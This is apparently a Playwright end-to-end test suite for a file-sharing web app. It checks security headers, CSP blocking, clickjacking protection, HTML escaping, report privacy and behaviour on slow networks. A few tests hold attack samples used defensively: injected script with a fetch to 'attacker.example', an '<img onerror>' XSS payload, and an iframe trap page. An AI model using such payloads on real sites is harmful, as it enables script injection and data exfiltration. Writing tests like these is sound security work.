import { createServer } from 'node:http';
import type { AddressInfo } from 'node:net';
import {
  accountTab,
  chooseFile,
  expect,
  sendFile,
  signUp,
  test,
  testWithRoutes,
  textFile,
} from './fixtures.ts';

test('every page comes with the strict headers', async ({ request }) => {
  for (const path of [
    '/',
    '/s/anything',
    '/account/inbox',
    '/download-worker.js',
    '/no-such-page',
  ]) {
    const headers = (await request.get(path)).headers();
    const policy = headers['content-security-policy'] ?? '';
    expect(policy, path).toContain("default-src 'none'");
    expect(policy, path).toContain("frame-ancestors 'none'");
    expect(policy, path).not.toMatch(/'unsafe-inline'|'unsafe-eval'|https?:|\*/);
    expect(headers, path).toMatchObject({
      'x-content-type-options': 'nosniff',
      'x-frame-options': 'DENY',
      'referrer-policy': 'no-referrer',
      'cross-origin-opener-policy': 'same-origin',
    });
    expect(headers['strict-transport-security'], path).toBeTruthy();
  }
  const api = (await request.get('/api/health')).headers();
  expect(api['content-security-policy']).toContain("default-src 'none'");
  expect(api['cache-control']).toBe('no-store');
});

test('injected code does not run and nothing can be sent elsewhere', async ({ page, problems }) => {
  await page.goto('/');
  const ran = await page.evaluate(async () => {
    const inline = document.createElement('script');
    inline.textContent = 'window.injected = "inline"';
    document.body.append(inline);
    const image = document.createElement('img');
    image.setAttribute('onerror', 'window.injected = "handler"');
    image.src = '/no-such-image.png';
    document.body.append(image);
    const sent = await fetch('https://attacker.example/').then(
      () => true,
      () => false,
    );
    await new Promise((resolve) => setTimeout(resolve, 300));
    return { injected: 'injected' in window, sent };
  });
  expect(ran).toEqual({ injected: false, sent: false });
  // The browser reported each of these, which is what this test asked for.
  expect(problems.length).toBeGreaterThan(0);
  problems.length = 0;
});

test('another site cannot show ours inside its page', async ({ page, baseURL, problems }) => {
  const server = createServer((_request, response) => {
    response.setHeader('content-type', 'text/html');
    response.end(`<title>Trap</title><iframe src="${baseURL ?? ''}/sign-in"></iframe>`);
  }).listen(0, '127.0.0.1');
  const loaded: string[] = [];
  page.on('request', (request) => {
    if (request.url().includes('/assets/')) loaded.push(request.url());
  });
  try {
    await new Promise((resolve) => server.once('listening', resolve));
    await page.goto(`http://127.0.0.1:${(server.address() as AddressInfo).port}/`);
    await page.waitForTimeout(1500);
    // A page that was allowed in would have fetched its code by now.
    expect(loaded).toEqual([]);
  } finally {
    server.close();
  }
  problems.length = 0;
});

test('names and messages from strangers are only ever text', async ({ page, other }) => {
  const trap = '<img src=x onerror="document.title=1">';
  await signUp(page);
  await accountTab(page, 'Inbox').click();
  await page.getByRole('button', { name: 'Make my inbox link' }).click();
  await other.goto(await page.getByLabel('Your inbox link').inputValue());
  await chooseFile(other, textFile('plain.txt', 'x'));
  await other.getByLabel('Your name (optional)').fill(trap);
  await other.getByLabel('Note (optional)').fill(`${trap}\u202e`);
  await other.getByRole('button', { name: 'Seal and send' }).click();
  await expect(other.getByRole('heading', { name: 'Delivered' })).toBeVisible();
  await page.getByRole('button', { name: 'Check for new files' }).click();
  await expect(page.getByText(trap).first()).toBeVisible();
  await expect(page.locator('main img')).toHaveCount(0);
  await expect(page).toHaveTitle(/Sealhand/);
});

test('a whole visit talks to nobody but us', async ({ page, other, baseURL }) => {
  const elsewhere: string[] = [];
  for (const visitor of [page, other]) {
    visitor.on('request', (request) => {
      const url = request.url();
      if (!url.startsWith(`${baseURL ?? ''}/`) && !/^(blob|data):/.test(url)) elsewhere.push(url);
    });
  }
  const link = await sendFile(page, textFile('visit.txt', 'x'), 'plum kettle');
  await other.goto(link);
  await other.getByLabel('Password from the sender').fill('plum kettle');
  await other.getByRole('button', { name: 'Open it' }).click();
  await expect(other.getByRole('heading', { name: 'Opened and saved' })).toBeVisible();
  expect(elsewhere).toEqual([]);
});

test('a harmful file is reported from its page or by its link', async ({ page, other }) => {
  const link = await sendFile(page, textFile('offer.txt', 'x'));
  const secret = link.split('#')[1] ?? '';
  const bodies: string[] = [];
  other.on('request', (request) => {
    if (request.url().endsWith('/report')) bodies.push(request.postData() ?? '');
  });
  await other.goto(link);
  await other.getByText('Report this file').click();
  await expect(other.getByRole('button', { name: 'Send report' })).toBeDisabled();
  await other.getByLabel('A virus or other harmful program').check();
  await other.getByRole('button', { name: 'Send report' }).click();
  await expect(other.getByRole('heading', { name: 'Report received' })).toBeFocused();

  await other.getByRole('link', { name: 'Report a file' }).click();
  await other.getByLabel('Link to the file').fill(link.slice(0, -5));
  await other.getByLabel('What should we know? (optional)').focus();
  await expect(other.getByText('Paste the whole link, including the part after #.')).toBeVisible();
  await other.getByLabel('Link to the file').fill(link);
  await other.getByLabel('A scam, or someone pretending to be someone else').check();
  await other.getByLabel('What should we know? (optional)').fill('It asked for my bank card.');
  await other.getByRole('button', { name: 'Send report' }).click();
  await expect(other.getByRole('heading', { name: 'Report received' })).toBeFocused();
  // Reporting must never give us the key to the file.
  expect(bodies).toHaveLength(2);
  for (const body of bodies) expect(body).not.toContain(secret);
});

test('the key of a reported file is shared only when the reporter says so', async ({
  page,
  other,
}) => {
  const link = await sendFile(page, textFile('offer.txt', 'x'));
  const bodies: Record<string, unknown>[] = [];
  other.on('request', (request) => {
    if (request.url().endsWith('/report')) {
      bodies.push(request.postDataJSON() as Record<string, unknown>);
    }
  });
  const share = other.getByLabel('Let the reviewer open this file');
  const report = async (agree: boolean) => {
    if (agree) await share.check();
    await other.getByLabel('A virus or other harmful program').check();
    await other.getByRole('button', { name: 'Send report' }).click();
    await expect(other.getByRole('heading', { name: 'Report received' })).toBeFocused();
  };
  await other.goto(link);
  await other.getByText('Report this file').click();
  await expect(other.getByText('If you open it first')).toBeVisible();
  await expect(share).toHaveCount(0);
  await other.getByRole('button', { name: 'Open it' }).click();
  await expect(other.getByRole('heading', { name: 'Opened and saved' })).toBeVisible();
  if (!(await share.isVisible())) await other.getByText('Report this file').click();
  await expect(share).not.toBeChecked();
  await report(true);
  await expect(other.getByText('A person will open the file to check it')).toBeVisible();
  expect(bodies).toHaveLength(1);
  expect(String(bodies[0]?.sealedKey).length).toBeGreaterThan(1500);
  // Sealed for the reviewer: neither the link's secret nor a readable key is in it.
  expect(JSON.stringify(bodies)).not.toContain(link.split('#')[1]);
  expect(JSON.stringify(bodies)).not.toMatch(/AGE-SECRET-KEY/i);
});

testWithRoutes(
  'a server that never answers is asked again',
  async ({ page, other, browserName }) => {
    test.skip(
      browserName !== 'chromium',
      'waits half a minute, and the code is the same everywhere',
    );
    test.slow();
    const link = await sendFile(page, textFile('patient.txt', 'x'));
    let asked = 0;
    await other.route('**/peek', async (route) => {
      // The first request is left hanging for ever.
      if (++asked > 1) await route.continue();
    });
    await other.goto(link);
    await expect(other.getByRole('button', { name: 'Open it' })).toBeVisible({
      timeout: 45_000,
    });
    expect(asked).toBe(2);
  },
);

test('a file gets through a slow connection', async ({ page, browserName }) => {
  test.skip(browserName !== 'chromium', 'only Chromium can slow the network down');
  test.slow();
  const session = await page.context().newCDPSession(page);
  await page.goto('/');
  await session.send('Network.enable');
  // About what a weak 3G signal gives.
  await session.send('Network.emulateNetworkConditions', {
    offline: false,
    latency: 400,
    downloadThroughput: 50_000,
    uploadThroughput: 30_000,
  });
  await chooseFile(page, textFile('slow.txt', 'slow '.repeat(60_000)));
  await page.getByRole('button', { name: 'Seal and get link' }).click();
  await expect(page.getByRole('heading', { name: 'Sealed and ready' })).toBeVisible({
    timeout: 60_000,
  });
  await page.goto(await page.getByLabel('Send this link').inputValue());
  await page.getByRole('button', { name: 'Open it' }).click();
  await expect(page.getByRole('heading', { name: 'Opened and saved' })).toBeVisible({
    timeout: 60_000,
  });
});
